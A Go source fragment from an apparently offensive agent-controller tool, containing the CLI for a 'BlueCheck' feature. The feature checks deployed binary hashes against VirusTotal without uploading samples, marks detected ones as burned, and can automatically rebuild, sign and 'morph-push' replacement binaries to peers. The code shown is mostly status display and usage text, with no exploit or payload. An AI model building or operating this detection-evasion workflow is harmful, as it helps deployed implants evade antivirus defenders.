		fmt.Println(tui.Err("no rebuild spec — set one with `bluecheck rebuild-config <spec.json>` or pass a path"))
		return "", spec, "", false
	}
	spec, err := loadRebuildSpec(specPath)
	if err != nil {
		fmt.Println(tui.Err("rebuild spec unusable: " + err.Error()))
		return "", spec, "", false
	}
	kitgenBin, err = resolveKitgen(spec.Kitgen)
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return "", spec, "", false
	}
	return specPath, spec, kitgenBin, true
}

// runBlueCheckHistory prints the recent BlueCheck audit trail (burns + auto-repair).
func runBlueCheckHistory() {
	if auditLog == nil {
		fmt.Println(tui.Warn("audit log unavailable"))
		return
	}
	entries := auditLog.Recent(200)
	shown := 0
	fmt.Printf("  %sRecent BlueCheck events%s (newest first)\n", tui.Bold+tui.Cyan, tui.Reset)
	for _, e := range entries {
		if e.Event != audit.EventBlueCheck {
			continue
		}
		fmt.Printf("  %s%s%s  %s\n", tui.Gray, e.Timestamp, tui.Reset, e.Detail)
		shown++
		if shown >= 30 {
			break
		}
	}
	if shown == 0 {
		fmt.Println("  No BlueCheck events recorded yet.")
	}
}

func applyBlueCheckConfig(cfg bluecheck.Config, okMsg string) {
	if err := blueCheck.UpdateConfig(cfg); err != nil {
		fmt.Println(tui.Err("BlueCheck: " + err.Error()))
		return
	}
	fmt.Println(tui.Ok("BlueCheck: " + okMsg))
}

func printBlueCheckStatus(st bluecheck.StatusView) {
	state := tui.Green + "enabled" + tui.Reset
	if !st.Enabled {
		state = tui.Gray + "disabled" + tui.Reset
	}
	vt := tui.Green + "VT ready" + tui.Reset
	if !st.VTConfigured {
		vt = tui.Yellow + "VT_API_KEY unset (lookups off)" + tui.Reset
	}
	interval := fmt.Sprintf("%dm", st.IntervalMinutes)
	if st.IntervalMinutes <= 0 {
		interval = "manual-only"
	}
	fmt.Printf("  %s%sBlueCheck%s  %s · %s · interval %s · tier %s (%d/min)\n",
		tui.Bold, tui.Cyan, tui.Reset, state, vt, interval, st.Tier, st.RatePerMin)

	s := st.Summary
	fmt.Printf("  %stracked %d%s · %sclean %d%s · %sburned %d%s · %sunknown %d%s · %serr %d%s\n",
		tui.Gray, s.Total, tui.Reset,
		tui.Green, s.Clean, tui.Reset,
		tui.Red, s.Burned, tui.Reset,
		tui.Yellow, s.Unknown, tui.Reset,
		tui.Gray, s.Errors, tui.Reset)

	if len(st.Artifacts) == 0 {
		fmt.Println("  No artifacts tracked. Add a folder (bluecheck watch <dir>) or a hash (bluecheck add <sha256>).")
	} else {
		fmt.Printf("  %s%-18s %-18s %-9s %-5s %s%s\n",
			tui.Gray, "LABEL", "HASH", "STATUS", "MAL", "SOURCE", tui.Reset)
		for _, a := range st.Artifacts {
			label := a.Label
			if label == "" {
				label = "(unlabeled)"
			}
			if len(label) > 18 {
				label = label[:15] + "..."
			}
			src := a.Source
			if len(src) > 30 {
				src = src[:27] + "..."
			}
			fmt.Printf("  %-18s %-18s %s %-5d %s\n",
				label, shortHash(a.Hash), blueCheckStatusCell(a.Status), a.Malicious, src)
		}
	}

	if len(st.Webhooks) > 0 {
		types := make([]string, 0, len(st.Webhooks))
		for _, w := range st.Webhooks {
			types = append(types, w.Type)
		}
		fmt.Printf("  %swebhooks: %s%s\n", tui.Gray, strings.Join(types, ", "), tui.Reset)
	}
}

// blueCheckStatusCell renders a fixed-width, colour-coded status cell.
func blueCheckStatusCell(status string) string {
	label := status
	color := tui.Gray
	switch status {
	case "clean":
		color = tui.Green
	case "burned":
		color = tui.Red
		label = "BURNED"
	case "unknown":
		color = tui.Yellow
	case "error":
		color = tui.Red
	}
	// pad to 9 visible chars, then colourise (avoids ANSI codes breaking %-9s).
	return color + fmt.Sprintf("%-9s", label) + tui.Reset
}

func printBlueCheckUsage() {
	fmt.Printf("  %sUsage:%s\n", tui.Yellow, tui.Reset)
	fmt.Printf("    bluecheck [status]              Show monitor state + tracked artifacts\n")
	fmt.Printf("    bluecheck check                 Force a VirusTotal recheck now\n")
	fmt.Printf("    bluecheck enable | disable      Toggle periodic checks\n")
	fmt.Printf("    bluecheck watch <dir>           Watch a folder (scanned one level deep)\n")
	fmt.Printf("    bluecheck unwatch <dir>         Stop watching a folder\n")
	fmt.Printf("    bluecheck add <sha256> [label]  Track a hash manually\n")
	fmt.Printf("    bluecheck rm <sha256>           Untrack a manual hash\n")
	fmt.Printf("    bluecheck interval <minutes>    Check cadence (0 = manual-only)\n")
	fmt.Printf("    bluecheck tier <free|pro>       Rate-limit tier\n")
	fmt.Printf("    bluecheck webhook list          List configured webhooks (masked)\n")
	fmt.Printf("    bluecheck webhook add <slack|discord|teams> <url>\n")
	fmt.Printf("    bluecheck webhook rm <index>    Remove a webhook by list index\n")
	fmt.Printf("    bluecheck webhook test          Send a test notification\n")
	fmt.Printf("  %sOn-burn auto-repair (opt-in, fail-closed):%s\n", tui.Yellow, tui.Reset)
	fmt.Printf("    bluecheck on-burn <notify|rebuild|morph>   Action on a clean→burned transition\n")
	fmt.Printf("    bluecheck rebuild-config <spec.json>       Controller-side build recipe (os/arch/…)\n")
	fmt.Printf("    bluecheck inventory                        Refresh + show peer→binary-hash map\n")
	fmt.Printf("    bluecheck rebuild [spec.json]              Force a local rebuild now (no push)\n")
	fmt.Printf("    bluecheck morph <sha256>                   Rebuild+sign+morph-push to peers on that hash\n")
	fmt.Printf("    bluecheck history                          Recent burns + auto-repair events\n")
	fmt.Printf("  %sLookup-only — BlueCheck never uploads samples. A hash present in VT = BURNED.\n", tui.Gray)
	fmt.Printf("  VT lookups require VT_API_KEY; auto-morph signing requires MORPH_SIGN_KEY (env only).\n")
	fmt.Printf("  Default action is notify; rebuild/morph fall back to notify when inputs are missing.%s\n", tui.Reset)
}

// isSHA256Hex reports whether s is exactly 64 lowercase hex characters.
func isSHA256Hex(s string) bool {
	if len(s) != 64 {
		return false
	}
	for _, c := range s {
		if !((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f')) {
			return false
		}
	}
	return true
}

// shortHash returns the first 16 chars of a hash with an ellipsis, for display.
func shortHash(h string) string {
	if len(h) > 16 {
		return h[:16] + "…"
	}
	return h
}
